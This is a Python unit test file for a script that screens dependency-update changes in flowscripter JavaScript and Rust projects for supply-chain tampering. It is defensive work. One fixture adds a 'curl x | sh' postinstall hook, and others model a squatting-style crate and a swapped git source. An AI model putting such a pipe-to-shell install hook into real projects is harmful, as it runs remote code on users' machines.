#!/usr/bin/env python3
"""Unit tests for trusted_update.py. Run: python3 -I actions/approve-flowscripter-updates/test_trusted_update.py"""
import importlib.util
import json
import os
import unittest

spec = importlib.util.spec_from_file_location(
    "trusted_update", os.path.join(os.path.dirname(os.path.abspath(__file__)), "trusted_update.py"))
tu = importlib.util.module_from_spec(spec)
spec.loader.exec_module(tu)

PKG = {"name": "@flowscripter/example-cli", "version": "0.0.0",
       "dependencies": {"@flowscripter/dynamic-cli-framework": "^12.2.12", "prettier": "^3.10.1"},
       "devDependencies": {"oxlint": "1.95.0"}}

LOCK = """{
  "lockfileVersion": 2,
  "workspaces": {
    "": {
      "name": "@flowscripter/example-cli",
      "dependencies": {
        "@flowscripter/dynamic-cli-framework": "^12.2.12",
        "prettier": "^3.10.1",
      },
    },
  },
  "packages": {
    "@flowscripter/dynamic-cli-framework": ["@flowscripter/dynamic-cli-framework@12.2.12", "", { "dependencies": { "prettier": "^3.10.1" } }, "sha512-a"],

    "prettier": ["prettier@3.10.1", "", {}, "sha512-b"],
  }
}
"""


def bump(pkg=None, lock=None):
    return {"package.json": json.dumps(pkg or PKG), "bun.lock": lock or LOCK}


def problems(head, files=("package.json", "bun.lock"), base=None):
    base = base or bump()
    return tu.problems_between(set(files), lambda side, path: (base if side == "base" else head).get(path))


FS_BUMP_PKG = dict(PKG, dependencies=dict(PKG["dependencies"], **{"@flowscripter/dynamic-cli-framework": "^12.3.0"}))
FS_BUMP_LOCK = LOCK.replace('"^12.2.12"', '"^12.3.0"').replace("framework@12.2.12", "framework@12.3.0").replace("sha512-a", "sha512-c")


class TrustedUpdate(unittest.TestCase):
    def test_flowscripter_only_bump_is_trusted(self):
        self.assertEqual(problems(bump(FS_BUMP_PKG, FS_BUMP_LOCK)), [])

    def test_lock_only_flowscripter_change_is_trusted(self):
        self.assertEqual(problems({"bun.lock": FS_BUMP_LOCK}, files=("bun.lock",)), [])

    def test_third_party_bump_in_package_json_is_not_trusted(self):
        pkg = dict(PKG, dependencies=dict(PKG["dependencies"], prettier="^3.11.0"))
        self.assertTrue(any("prettier" in p for p in problems(bump(pkg))))

    def test_new_transitive_third_party_package_is_not_trusted(self):
        lock = FS_BUMP_LOCK.replace('"prettier": ["prettier@3.10.1", "", {}, "sha512-b"],',
                                    '"prettier": ["prettier@3.10.1", "", {}, "sha512-b"],\n\n    "left-pad": ["left-pad@1.3.0", "", {}, "sha512-d"],')
        self.assertTrue(any("left-pad" in p for p in problems(bump(FS_BUMP_PKG, lock))))

    def test_changed_third_party_lock_entry_is_not_trusted(self):
        lock = FS_BUMP_LOCK.replace("prettier@3.10.1", "prettier@3.10.2")
        self.assertTrue(any("prettier" in p for p in problems(bump(FS_BUMP_PKG, lock))))

    def test_other_package_json_field_is_not_trusted(self):
        pkg = dict(FS_BUMP_PKG, scripts={"postinstall": "curl x | sh"})
        self.assertEqual(problems(bump(pkg, FS_BUMP_LOCK)), ["package.json field scripts changed"])

    def test_other_file_is_not_trusted(self):
        self.assertEqual(problems(bump(FS_BUMP_PKG, FS_BUMP_LOCK), files=("package.json", "bun.lock", "src/a.ts")),
                         ["changes src/a.ts"])

    def test_unparseable_lock_is_not_trusted(self):
        self.assertTrue(any("could not parse" in p for p in problems(bump(FS_BUMP_PKG, "{not json"))))

    def test_lock_package_name(self):
        self.assertEqual(tu.lock_package_name(["@flowscripter/x@1.2.3", ""]), "@flowscripter/x")
        self.assertEqual(tu.lock_package_name(["prettier@3.1.0", ""]), "prettier")


TOML = """[package]
name = "flowscripter_template_bun_rust_library"
version = "0.0.0"

[dependencies]
flowscripter_template_rust_library = "1.1.42"
num-traits = "0.2"

[dev-dependencies]
wasm-bindgen-test = { version = "0.3.80", default-features = false }
"""

CARGO_LOCK = """version = 4

[[package]]
name = "flowscripter_template_bun_rust_library"
version = "0.0.0"
dependencies = [
 "flowscripter_template_rust_library",
 "num-traits",
]

[[package]]
name = "flowscripter_template_rust_library"
version = "1.1.42"
source = "registry+https://github.com/rust-lang/crates.io-index"
checksum = "76eb"

[[package]]
name = "num-traits"
version = "0.2.18"
source = "registry+https://github.com/rust-lang/crates.io-index"
checksum = "c938"
"""

CRATE_BUMP_TOML = TOML.replace('"1.1.42"', '"1.1.45"')
CRATE_BUMP_LOCK = CARGO_LOCK.replace('"1.1.42"', '"1.1.45"').replace("76eb", "ce98")
CARGO_FILES = ("Cargo.toml", "Cargo.lock")


def cargo(toml=TOML, lock=CARGO_LOCK):
    return {"Cargo.toml": toml, "Cargo.lock": lock}


class TrustedCargoUpdate(unittest.TestCase):
    def check(self, head, files=CARGO_FILES):
        return problems(head, files, cargo())

    def test_flowscripter_crate_bump_is_trusted(self):
        self.assertEqual(self.check(cargo(CRATE_BUMP_TOML, CRATE_BUMP_LOCK)), [])

    def test_lock_only_flowscripter_crate_bump_is_trusted(self):
        self.assertEqual(self.check(cargo(lock=CRATE_BUMP_LOCK), ("Cargo.lock",)), [])

    def test_third_party_crate_bump_in_lock_is_not_trusted(self):
        lock = CRATE_BUMP_LOCK.replace('"0.2.18"', '"0.2.19"')
        self.assertEqual(self.check(cargo(CRATE_BUMP_TOML, lock)), ["Cargo.lock package num-traits changes"])

    def test_third_party_requirement_change_is_not_trusted(self):
        toml = CRATE_BUMP_TOML.replace('num-traits = "0.2"', 'num-traits = "0.3"')
        self.assertIn("Cargo.toml [dependencies] changes num-traits", self.check(cargo(toml, CRATE_BUMP_LOCK)))

    def test_new_flowscripter_named_crate_is_not_trusted(self):
        lock = CRATE_BUMP_LOCK + '\n[[package]]\nname = "flowscripter-squat"\nversion = "0.1.0"\n'
        self.assertEqual(self.check(cargo(CRATE_BUMP_TOML, lock)), ["Cargo.lock package flowscripter-squat changes"])

    def test_new_flowscripter_named_dependency_is_not_trusted(self):
        toml = CRATE_BUMP_TOML.replace('num-traits = "0.2"', 'num-traits = "0.2"\nflowscripter-squat = "0.1"')
        self.assertIn("Cargo.toml [dependencies] changes flowscripter-squat", self.check(cargo(toml, CRATE_BUMP_LOCK)))

    def test_flowscripter_dependency_source_change_is_not_trusted(self):
        toml = TOML.replace('flowscripter_template_rust_library = "1.1.42"',
                            'flowscripter_template_rust_library = { version = "1.1.45", git = "https://example.com/x" }')
        self.assertIn("Cargo.toml [dependencies] changes flowscripter_template_rust_library",
                      self.check(cargo(toml, CRATE_BUMP_LOCK)))

    def test_other_cargo_toml_table_is_not_trusted(self):
        toml = CRATE_BUMP_TOML + "\n[build]\nrustflags = [\"-C\", \"x\"]\n"
        self.assertEqual(self.check(cargo(toml, CRATE_BUMP_LOCK)), ["Cargo.toml [build] changed"])

    def test_unparseable_cargo_lock_is_not_trusted(self):
        self.assertTrue(any("could not parse" in p for p in self.check(cargo(CRATE_BUMP_TOML, "[[package"))))

if __name__ == "__main__":
    unittest.main()
